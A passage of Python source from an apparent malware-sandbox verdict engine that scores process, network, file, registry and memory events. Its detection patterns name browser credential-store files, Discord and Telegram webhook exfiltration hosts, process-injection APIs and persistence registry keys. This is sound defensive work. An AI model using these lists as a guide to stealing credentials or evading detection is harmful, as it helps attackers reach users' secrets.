                        elapsed_ms=elapsed_ms,
                        pid=pid,
                        emit_queue=to_emit,
                    )
                elif action_up == "CLIPBOARD_MODIFIED":
                    pass
                elif not (event.severity in (Severity.INFO, Severity.GOOD) and action_up.endswith(("_READY", "_ARMED"))):
                    if not self._is_benign_browser_event_locked(event, details):
                        self._record_rule_locked(
                            "SUSP_EVASION_SLEEP_OR_VM",
                            evidence=event.summary or event.target or action_up,
                            elapsed_ms=elapsed_ms,
                            pid=pid,
                            emit_queue=to_emit,
                        )
            elif cat == EventCategory.ETW:
                self._eval_etw_locked(event, action_up, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.SELF_PROTECT:
                self._eval_self_protect_locked(event, action_up, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.SYSTEM:
                if action_up in ("TARGET_CLEAN_EXIT", "CLEAN_EXIT") and self._score < 25:
                    self._record_rule_locked(
                        "GOOD_CLEAN_EXIT",
                        evidence=event.summary or "Target exited cleanly with code 0",
                        elapsed_ms=elapsed_ms,
                        pid=pid,
                        allow_transition=False,
                        emit_queue=to_emit,
                    )

            if self._custom_rules and not self._is_benign_browser_event_locked(event, details):
                self._eval_custom_rules_locked(event, details, pid, elapsed_ms, to_emit)

        self._flush_emits(to_emit)

    def _eval_custom_rules_locked(
        self,
        event: TelemetryEvent,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        parts = [event.target or "", event.summary or ""]
        for key in ("cmdline", "command_line", "command", "script_block", "path", "key", "value_data", "domain"):
            val = details.get(key)
            if val:
                parts.append(str(val))
        for list_key in ("commands", "urls", "file_paths", "registry_paths"):
            seq = details.get(list_key)
            if isinstance(seq, list) and seq:
                parts.append(" ".join(str(x) for x in seq[:20]))
        haystack = " ".join(p for p in parts if p).strip()
        if not haystack:
            return
        for cr in self._custom_rules:
            if event.category not in cr.categories:
                continue
            m = cr.pattern.search(haystack)
            if m is not None:
                snippet = haystack[max(0, m.start() - 30) : min(len(haystack), m.end() + 90)].strip()
                self._record_rule_locked(
                    cr.rule.rule_id,
                    evidence=snippet[:200],
                    elapsed_ms=elapsed_ms,
                    pid=pid,
                    emit_queue=emit_queue,
                )

    def _eval_process_locked(
        self,
        event: TelemetryEvent,
        action_up: str,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        if "EXIT" in action_up or "TERMINAT" in action_up:
            return
        proc_name = (event.process_name or str(details.get("name", ""))).lower()
        exe_path = str(details.get("exe_path") or details.get("path") or event.target or "").lower()
        cmdline = str(details.get("cmdline") or details.get("command_line") or event.target or event.summary or "")
        is_root = bool(details.get("is_root", False)) or action_up == "PROCESS_ROOT"

        if not is_root and is_benign_browser_process(proc_name, exe_path):
            if pid is not None:
                self._benign_browser_pids.add(pid)
            return

        if not is_root and exe_path and any(frag in exe_path for frag in _STAGING_DIR_FRAGMENTS):
            if pid is not None:
                self._suspicious_pids.add(pid)

        if not is_root and proc_name in _SHELL_CHILDREN:
            self._record_rule_locked(
                "SUSP_SHELL_SPAWN",
                evidence=f"{proc_name}: {cmdline[:140]}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if not is_root and exe_path and any(frag in exe_path for frag in _STAGING_DIR_FRAGMENTS):
            self._record_rule_locked(
                "SUSP_TEMP_EXEC_DROP",
                evidence=f"Process launched from staging path: {exe_path}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if cmdline:
            self._inspect_command_text_locked(cmdline, pid=pid, elapsed_ms=elapsed_ms, emit_queue=emit_queue)

    def _eval_network_locked(
        self,
        event: TelemetryEvent,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        action_up = (event.action or "").upper()
        if action_up in _NON_CONN_NET_ACTIONS or action_up.endswith(("_READY", "_ARMED")):
            return
        if self._is_benign_browser_event_locked(event, details):
            return

        if action_up == "FAKE_NET_FOOLED":
            host = str(details.get("host") or "").strip()
            path = str(details.get("path") or "").strip()
            method = str(details.get("method") or "GET").strip()
            self._record_rule_locked(
                "SUSP_FAKE_NET_C2_BEACON",
                evidence=f"FakeNet intercepted {method} {(host + path if host and not path.startswith('http') else path or host)[:140]}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            blob_fn = f"{host} {path} {details.get('body_preview', '')}".lower()
            if any(wh in blob_fn for wh in _WEBHOOK_DOMAINS):
                self._record_rule_locked(
                    "SUSP_MEM_WEBHOOK_OR_CRED",
                    evidence=f"FakeNet webhook/exfil request: {(host + path)[:140]}",
                    elapsed_ms=elapsed_ms,
                    pid=pid,
                    emit_queue=emit_queue,
                )
            return

        remote_ip = str(details.get("remote_ip", "")).strip()
        domain = str(details.get("domain") or details.get("sni") or details.get("host") or "").strip().lower()
        remote_port_raw = details.get("remote_port")

        if domain and self._allowlist.is_ignored_domain(domain):
            return

        # Raw-socket SIO_RCVALL events (TLS_SNI_CAPTURED / HTTP_HOST_CAPTURED) carry no originating PID;
        # ignore host-wide SNI events unless their destination IP matches a PID-tracked target socket.
        if action_up in ("TLS_SNI_CAPTURED", "HTTP_HOST_CAPTURED") and pid is None:
            if not remote_ip or remote_ip not in self._known_target_ips:
                return

        if not remote_ip and event.target:
            target_str = event.target.strip()
            if target_str.startswith("[") and "]:" in target_str:
                ip_part, port_part = target_str[1:].split("]:", 1)
                remote_ip = ip_part
                if remote_port_raw is None and port_part.isdigit():
                    remote_port_raw = int(port_part)
            elif target_str.count(":") == 1:
                parts = target_str.split(":", 1)
                remote_ip = parts[0]
                if remote_port_raw is None and parts[1].isdigit():
                    remote_port_raw = int(parts[1])
            elif target_str:
                remote_ip = target_str

        remote_port = 0
        try:
            if remote_port_raw is not None:
                remote_port = int(remote_port_raw)
        except Exception:
            remote_port = 0

        ip_lower = remote_ip.lower()
        is_local = ip_lower in _LOOPBACK_OR_UNSPEC or ip_lower.startswith("127.")
        if pid is not None and remote_ip and not is_local:
            self._known_target_ips.add(remote_ip)

        if (
            not is_local
            and _is_valid_ip_literal(remote_ip)
            and not domain
            and not details.get("has_dns")
        ):
            self._record_rule_locked(
                "SUSP_RAW_IP_CONN",
                evidence=f"{remote_ip}:{remote_port}" if remote_port else remote_ip,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if not is_local and remote_port > 0 and remote_port not in _STANDARD_NET_PORTS:
            self._record_rule_locked(
                "SUSP_NONSTANDARD_PORT",
                evidence=f"Remote endpoint {remote_ip or domain}:{remote_port}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        blob = f"{domain} {event.target} {event.summary}".lower()
        if any(wh in blob for wh in _WEBHOOK_DOMAINS):
            self._record_rule_locked(
                "SUSP_MEM_WEBHOOK_OR_CRED",
                evidence=f"Suspicious webhook/exfil network target: {(domain or event.target)[:140]}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

    def _eval_dns_locked(
        self,
        event: TelemetryEvent,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        domain = str(details.get("domain") or event.target or event.summary or "").lower()
        if self._allowlist.is_ignored_domain(domain):
            return
        if any(wh in domain for wh in _WEBHOOK_DOMAINS):
            self._record_rule_locked(
                "SUSP_MEM_WEBHOOK_OR_CRED",
                evidence=f"Suspicious DNS domain query: {domain[:140]}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

    def _eval_file_locked(
        self,
        event: TelemetryEvent,
        action_up: str,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        path = str(details.get("path") or event.target or "").strip()
        path_lower = path.lower()

        is_write_op = any(
            k in action_up for k in ("CREAT", "MODIF", "WRIT", "RENAM", "DELET", "TAMPER", "BURST")
        )

        if details.get("tamper_target") == "voidbox_files" or (
            any(
                tok in path_lower
                for tok in (
                    "\\voidbox_reports\\",
                    "\\analysis_report.md",
                    "\\ai_analysis_report.md",
                    "\\behavior_graph.html",
                    "\\voidbox.exe",
                )
            )
            and is_write_op
        ):
            self._record_rule_locked(
                "DANG_TAMPER_VOIDBOX_FILES",
                evidence=f"{action_up}: {path}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return

        if "\\microsoft\\windows\\start menu\\programs\\startup\\" in path_lower and is_write_op:
            self._record_rule_locked(
                "DANG_AUTORUN_PERSISTENCE",
                evidence=f"Startup folder write: {path}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        target_is_browser = getattr(self, "_target_name_lower", "") in {
            "msedge.exe",
            "chrome.exe",
            "firefox.exe",
            "brave.exe",
            "opera.exe",
            "vivaldi.exe",
        }
        if not target_is_browser and any(
            frag in path_lower
            for frag in (
                "\\google\\chrome\\user data\\",
                "\\microsoft\\edge\\user data\\",
                "\\mozilla\\firefox\\profiles\\",
                "\\login data",
                "\\local state",
                "logins.json",
                "key4.db",
            )
        ):
            self._record_rule_locked(
                "DANG_CREDENTIAL_LSASS_BROWSER",
                evidence=f"Browser credential store access: {path}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        is_browser_crx_temp = "\\scoped_dir" in path_lower or "\\crx_install\\" in path_lower
        if is_write_op and "DELET" not in action_up and not is_browser_crx_temp:
            if any(frag in path_lower for frag in _STAGING_DIR_FRAGMENTS) and any(
                path_lower.endswith(ext) for ext in _EXEC_SCRIPT_EXTS
            ):
                self._record_rule_locked(
                    "SUSP_TEMP_EXEC_DROP",
                    evidence=f"Dropped executable/script: {path}",
                    elapsed_ms=elapsed_ms,
                    pid=pid,
                    emit_queue=emit_queue,
                )

        if action_up == "ZIP_BOMB_SUSPECTED":
            self._record_rule_locked(
                "SUSP_ZIP_BOMB",
                evidence=event.summary or path or "Zip bomb headers detected",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return

        if action_up in ("RANSOMWARE_BURST", "FILE_BURST"):
            self._record_rule_locked(
                "DANG_RANSOMWARE_BURST",
                evidence=event.summary or path or "Ransomware burst detected",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
        elif is_write_op and path_lower and "\\_mei" not in path_lower:
            is_temp_scratch = (
                "\\appdata\\local\\temp\\" in path_lower
                and (
                    path_lower.endswith(".tmp")
                    or "\\importer_0_" in path_lower
                    or "\\is-" in path_lower
                    or "\\scoped_dir" in path_lower
                    or "\\crx_install\\" in path_lower
                )
            )
            is_browser_profile_noise = any(
                frag in path_lower
                for frag in (
                    "\\microsoft\\edge\\",
                    "\\google\\chrome\\user data\\",
                    "\\mozilla\\firefox\\profiles\\",
                    "\\scoped_dir",
                    "\\crashpad\\",
                    "\\code cache\\",
                    "\\gpucache\\",
                    "\\shadercache\\",
                    "\\service worker\\",
                    "\\indexeddb\\",
                    "\\local storage\\",
                    "\\blob_storage\\",
                    "\\ebwebview\\",
                    "\\voidbox_reports\\",
                    "\\quick launch\\user pinned\\taskbar\\microsoft edge.lnk",
                    "\\quick launch\\microsoft edge.lnk",
                )
            )
            is_ransom_ext = any(
                path_lower.endswith(ext)
                for ext in (".locked", ".enc", ".encrypted", ".crypt", ".crypted", ".lockbit", ".akira")
            )
            is_destructive_op = ("RENAM" in action_up) or ("DELET" in action_up) or is_ransom_ext
            is_user_doc_dir = any(
                frag in path_lower
                for frag in (
                    "\\desktop\\",
                    "\\documents\\",
                    "\\pictures\\",
                    "\\downloads\\",
                    "\\music\\",
                    "\\videos\\",
                    "\\sandboxshare\\",
                )
            )
            # Creating normal app cache/temp files inside AppData\Local is not ransomware unless renaming/deleting/encrypting
            is_benign_appdata_create = (
                ("\\appdata\\local\\" in path_lower or "\\appdata\\roaming\\" in path_lower)
                and not is_user_doc_dir
                and not is_destructive_op
            )
            if not is_temp_scratch and not is_browser_profile_noise and not is_benign_appdata_create:
                self._recent_file_ops.append((elapsed_ms, path_lower))
                cutoff = elapsed_ms - 4000.0
                while self._recent_file_ops and self._recent_file_ops[0][0] < cutoff:
                    self._recent_file_ops.popleft()
                distinct_paths = {p for _, p in self._recent_file_ops}
                if len(distinct_paths) >= 12 or len(self._recent_file_ops) >= 18:
                    self._record_rule_locked(
                        "DANG_RANSOMWARE_BURST",
                        evidence=f"{len(distinct_paths)} distinct files modified within 4s window",
                        elapsed_ms=elapsed_ms,
                        pid=pid,
                        emit_queue=emit_queue,
                    )

    def _eval_registry_locked(
        self,
        event: TelemetryEvent,
        action_up: str,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        if action_up.endswith(("_READY", "_ARMED")) and event.severity in (Severity.INFO, Severity.GOOD):
            return
        if action_up in ("SCHTASKS_CREATED", "SCHTASKS_MODIFIED"):
            self._record_rule_locked(
                "DANG_SCHTASKS_PERSISTENCE",
                evidence=str(details.get("command") or event.target or event.summary)[:160],
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return
        if action_up == "WMI_PERSISTENCE_REGISTERED":
            self._record_rule_locked(
                "DANG_WMI_PERSISTENCE",
                evidence=str(details.get("consumer") or event.target or event.summary)[:160],
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return
        if action_up in ("REG_DELETE", "REG_VALUE_DELETED"):
            return
        key = str(details.get("key_path") or details.get("key") or event.target or "").lower()
        val_name = str(details.get("value_name") or "").lower()
        val_data = str(details.get("new_value") or details.get("value_data") or "").lower()
        summary_low = str(event.summary or "").lower()
        combined = f"{key} {val_name} {val_data or summary_low}"

        if any(tok in f"{key} {val_name}" or tok in summary_low for tok in ("disabletaskmgr", "disableregistrytools", "disablecmd")):
            raw_v = val_data.strip()
            # Ignore remediation / benign resets writing 0
            if raw_v in ("0", "0x0", "0x00000000", "false"):
                return
            self._record_rule_locked(
                "DANG_TAMPER_POLICY_TOOL",
                evidence=f"{event.target} {val_name}={val_data or event.summary}".strip()[:160],
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return

        if any(
            tok in key
            for tok in (
                "\\currentversion\\run",
                "\\currentversion\\runonce",
                "\\winlogon",
                "\\image file execution options",
                "\\currentcontrolset\\services\\",
            )
        ):
            is_benign_browser_autolaunch = (
                ("microsoftedgeautolaunch_" in key or "microsoftedgeautolaunch_" in val_name)
                and (
                    "\\microsoft\\edge\\application\\msedge.exe" in val_data
                    or not val_data.strip()
                )
            )
            if is_benign_browser_autolaunch:
                return
            self._record_rule_locked(
                "DANG_AUTORUN_PERSISTENCE",
                evidence=f"Registry persistence key: {event.target or key}"[:160],
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return

        if any(tok in combined for tok in ("windows defender", "disablerealtimemonitoring", "enablefirewall", "mpsvc")):
            self._record_rule_locked(
                "DANG_DEFENSE_DISABLE",
                evidence=f"Security registry tampering: {event.target or key}"[:160],
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return

        self._record_rule_locked(
            "SUSP_SUSPICIOUS_REGISTRY_READ_WRITE",
            evidence=f"{event.action}: {event.target or event.summary}"[:160],
            elapsed_ms=elapsed_ms,
            pid=pid,
            emit_queue=emit_queue,
        )

    def _eval_memory_locked(
        self,
        event: TelemetryEvent,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        if (event.action or "").upper() == "YARA_MATCH":
            y_sev = str(details.get("severity") or event.severity.value).upper()
            y_name = str(details.get("rule_name") or "unknown")
            y_src = str(details.get("source_type") or "file")
            y_mitre = str(details.get("mitre_id") or "")
            # Do not flag signed, unpacked binaries solely on generic Win32 API cluster YARA rules
            target_low = (event.target or "").strip().lower()
            if (
                getattr(self, "_target_is_signed_unpacked", False)
                and y_name == "VoidBox_Process_Injection_APIs"
                and target_low
                and target_low == getattr(self, "_target_path_lower", "")
            ):
                return
            rule_id = "DANG_YARA_MATCH" if y_sev in ("HIGH", "CRITICAL") else "SUSP_YARA_MATCH"
            ev_txt = f"YARA[{y_src}] {y_name} ({y_mitre or 'signature'}) on {event.target}"
            self._record_rule_locked(
                rule_id,
                evidence=ev_txt[:220],
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
            return

        webhooks = [str(x) for x in details.get("webhooks", [])]
        urls = [str(x) for x in details.get("urls", [])]
        commands = [str(x) for x in details.get("commands", [])]
        reg_paths = [str(x) for x in details.get("registry_paths", [])]
        susp_apis = [str(x) for x in details.get("suspicious_apis", [])]
        evasion_strs = [str(x) for x in details.get("evasion_strings", [])]

        cred_hits = [
            s
            for s in (urls + webhooks + [event.summary])
            if any(
                k in s.lower()
                for k in (
                    "discord.com/api/webhooks",
                    "discordapp.com/api/webhooks",
                    "api.telegram.org",
                    "hooks.slack.com",
                    "webhook.site",
                    "authorization: bearer",
                    "login data",
                    "discord_token",
                    "bot_token",
                )
            )
        ]
        if webhooks or cred_hits:
            self._record_rule_locked(
                "SUSP_MEM_WEBHOOK_OR_CRED",
                evidence=f"Memory IOC: {(webhooks + cred_hits)[0][:150]}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if evasion_strs:
            self._record_rule_locked(
                "SUSP_EVASION_SLEEP_OR_VM",
                evidence=f"Memory evasion strings: {', '.join(evasion_strs[:5])}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        api_set = {a.lower() for a in susp_apis}
        if "virtualallocex" in api_set and bool(
            api_set.intersection({"writeprocessmemory", "createremotethread", "ntunmapviewofsection"})
        ):
            self._record_rule_locked(
                "DANG_PROCESS_INJECTION_CHAIN",
                evidence=f"Memory API strings: {', '.join(susp_apis[:6])}",
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        for rp in reg_paths:
            rp_low = rp.lower()
            if any(k in rp_low for k in ("disabletaskmgr", "disableregistrytools", "disablecmd")):
                self._record_rule_locked(
                    "DANG_TAMPER_POLICY_TOOL",
                    evidence=f"Memory registry string: {rp[:140]}",
                    elapsed_ms=elapsed_ms,
                    pid=pid,
                    emit_queue=emit_queue,
                )
            elif "currentversion\\run" in rp_low:
                self._record_rule_locked(
                    "SUSP_SUSPICIOUS_REGISTRY_READ_WRITE",
                    evidence=f"Memory persistence path: {rp[:140]}",
                    elapsed_ms=elapsed_ms,
                    pid=pid,
                    emit_queue=emit_queue,
                )

        for cmd in commands:
            self._inspect_command_text_locked(cmd, pid=pid, elapsed_ms=elapsed_ms, emit_queue=emit_queue)

    def _eval_etw_locked(
        self,
        event: TelemetryEvent,
        action_up: str,
        details: dict,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        if action_up.endswith(("_READY", "_ARMED", "_UNAVAILABLE")) and event.severity in (
            Severity.INFO,
            Severity.GOOD,
            Severity.LOW,
        ):
            return
        text = str(details.get("command") or details.get("script_block") or event.target or event.summary or "")
        if "INJECT" in action_up or "REMOTE_THREAD" in action_up:
            self._record_rule_locked(
                "DANG_PROCESS_INJECTION_CHAIN",
                evidence=event.summary or event.target,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
        elif text:
            self._inspect_command_text_locked(text, pid=pid, elapsed_ms=elapsed_ms, emit_queue=emit_queue)

    def _eval_self_protect_locked(
        self,
        event: TelemetryEvent,
        action_up: str,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        if event.severity in (Severity.INFO, Severity.GOOD) and not any(
            k in action_up for k in ("TAMPER", "KILL", "POLICY", "ALERT", "VIOLATION")
        ):
            return
        blob = f"{action_up} {event.target} {event.summary}".lower()
        if "policy" in blob or any(k in blob for k in ("disabletaskmgr", "disableregistrytools", "disablecmd")):
            self._record_rule_locked(
                "DANG_TAMPER_POLICY_TOOL",
                evidence=event.summary or event.target,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
        elif "killer" in blob or "taskkill" in blob or "taskmgr" in blob:
            self._record_rule_locked(
                "DANG_TAMPER_KILLER_CMD",
                evidence=event.summary or event.target,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )
        else:
            self._record_rule_locked(
                "DANG_TAMPER_VOIDBOX_FILES",
                evidence=event.summary or event.target or action_up,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

    def _inspect_command_text_locked(
        self,
        text: str,
        *,
        pid: Optional[int],
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        if not text:
            return
        low = text.lower()
        snippet = text.strip()[:160]

        is_ps = "powershell" in low or "pwsh" in low
        has_enc = bool(_PS_ENC_FLAG_RE.search(text) or "frombase64string" in low)
        has_hidden = bool(_HIDDEN_PS_FLAGS_RE.search(text))
        has_bypass = bool(_BYPASS_PS_RE.search(text))

        if has_enc or text.count("^") >= 3:
            self._record_rule_locked(
                "SUSP_ENCODED_STRINGS",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if is_ps and has_enc and (has_hidden or has_bypass):
            self._record_rule_locked(
                "DANG_ENCODED_HIDDEN_PS",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _LOLBIN_DL_RE.search(text):
            self._record_rule_locked(
                "DANG_LOLBIN_DOWNLOAD_EXEC",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _DEFENSE_DISABLE_RE.search(text):
            self._record_rule_locked(
                "DANG_DEFENSE_DISABLE",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _POLICY_TAMPER_RE.search(text):
            self._record_rule_locked(
                "DANG_TAMPER_POLICY_TOOL",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _KILLER_CMD_RE.search(text):
            self._record_rule_locked(
                "DANG_TAMPER_KILLER_CMD",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _AUTORUN_CMD_RE.search(text):
            self._record_rule_locked(
                "DANG_AUTORUN_PERSISTENCE",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _CRED_CMD_RE.search(text):
            self._record_rule_locked(
                "DANG_CREDENTIAL_LSASS_BROWSER",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if _RECON_RE.search(text):
            self._record_rule_locked(
                "SUSP_RECON_COMMAND",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

        if any(wh in low for wh in _WEBHOOK_DOMAINS):
            self._record_rule_locked(
                "SUSP_MEM_WEBHOOK_OR_CRED",
                evidence=snippet,
                elapsed_ms=elapsed_ms,
                pid=pid,
                emit_queue=emit_queue,
            )

    @staticmethod
    def _tier_for_score(score: int) -> VerdictStatus:
        if score >= 60:
            return VerdictStatus.DANGEROUS
        if score >= 25:
            return VerdictStatus.SUSPICIOUS
        return VerdictStatus.GOOD

    def _record_rule_locked(
        self,
        rule_id: str,
        *,
        evidence: str,
        elapsed_ms: float,
        pid: Optional[int],
        emit_queue: list[dict],
        allow_transition: bool = True,
    ) -> None:
        rule = self._rules_by_id.get(rule_id)
        if rule is None:
            return

        existing = self._hits.get(rule_id)
        if existing is not None:
            existing.occurrences += 1
            if evidence and evidence not in existing.evidence and len(existing.evidence) < 220:
                existing.evidence = f"{existing.evidence}; {evidence}" if existing.evidence else evidence
            return

        hit = HeuristicHit(
            rule_id=rule.rule_id,
            title=rule.title,
            verdict_tier=rule.verdict_tier,
            score_delta=rule.score_delta,
            first_seen_ms=round(elapsed_ms, 2),
            occurrences=1,
            evidence=evidence[:260],
            pid=pid,
            mitre_id=rule.mitre_id,
            mitre_tactic=rule.mitre_tactic,
        )
        self._hits[rule_id] = hit
        self._score += rule.score_delta

        mitre_suffix = f" [{rule.mitre_id}]" if rule.mitre_id else ""
        if rule.score_delta > 0:
            self._reason = f"{rule.title} ({rule.rule_id}{mitre_suffix})"

        if rule.verdict_tier == VerdictStatus.GOOD:
            sev = Severity.GOOD
        elif rule.verdict_tier == VerdictStatus.SUSPICIOUS:
            sev = Severity.MEDIUM
        else:
            sev = Severity.CRITICAL if rule.score_delta >= 70 else Severity.HIGH

        emit_queue.append(
            {
                "category": EventCategory.HEURISTIC,
                "severity": sev,
                "action": rule.rule_id,
                "pid": pid,
                "target": evidence[:200],
                "summary": f"[{rule.verdict_tier.value}]{mitre_suffix} {rule.title} (+{rule.score_delta}): {evidence[:160]}",
                "details": {
                    "rule_id": rule.rule_id,
                    "tier": rule.verdict_tier.value,
                    "score_delta": rule.score_delta,
                    "total_score": self._score,
                    "mitre_id": rule.mitre_id,
                    "mitre_tactic": rule.mitre_tactic,
                    "evidence": evidence,
                },
                "elapsed_ms": elapsed_ms,
            }
        )

        if allow_transition and self._status != VerdictStatus.KILLED:
            new_tier = self._tier_for_score(self._score)
            if self._tier_rank(new_tier) > self._tier_rank(self._status):
                self._apply_transition_locked(
                    to_status=new_tier,
                    reason=f"Triggered {rule.rule_id} ({rule.title}), total score={self._score}",
                    rule_id=rule.rule_id,
                    elapsed_ms=elapsed_ms,
                    emit_queue=emit_queue,
                )

    @staticmethod
    def _tier_rank(status: VerdictStatus) -> int:
        order = {
            VerdictStatus.IDLE: 0,
            VerdictStatus.GOOD: 1,
            VerdictStatus.SUSPICIOUS: 2,
            VerdictStatus.DANGEROUS: 3,
            VerdictStatus.KILLED: 4,
        }
        return order.get(status, 0)

    def _apply_transition_locked(
        self,
        *,
        to_status: VerdictStatus,
        reason: str,
        rule_id: str,
        elapsed_ms: float,
        emit_queue: list[dict],
    ) -> None:
        from_status = self._status
        if to_status == from_status:
            return
        self._status = to_status
        self._reason = reason
        tr = VerdictTransition(
            elapsed_ms=round(elapsed_ms, 2),
            timestamp_iso=utc_now_iso(),
            from_status=from_status,
            to_status=to_status,
            score=self._score,
            reason=reason,
            rule_id=rule_id,
        )
        self._transitions.append(tr)

        if to_status == VerdictStatus.GOOD:
            sev = Severity.GOOD
        elif to_status == VerdictStatus.SUSPICIOUS:
            sev = Severity.MEDIUM
        elif to_status == VerdictStatus.DANGEROUS:
            sev = Severity.HIGH
        else:
            sev = Severity.CRITICAL

        emit_queue.append(
            {
                "category": EventCategory.VERDICT,
                "severity": sev,
                "action": f"VERDICT_{to_status.value}",
                "target": to_status.value,
                "summary": f"[{to_status.value}] Verdict escalated {from_status.value} -> {to_status.value} (score {self._score}): {reason}",
                "details": {
                    "from_status": from_status.value,
                    "to_status": to_status.value,
                    "score": self._score,
                    "rule_id": rule_id,
                    "reason": reason,
                },
                "elapsed_ms": elapsed_ms,
            }
        )

    def _flush_emits(self, items: list[dict]) -> None:
        for item in items:
            self._event_bus.emit(
                item["category"],
                item["severity"],
                item["action"],
                item["summary"],
                pid=item.get("pid"),
                target=item.get("target", ""),
                details=item.get("details"),
                elapsed_ms=item.get("elapsed_ms"),
            )
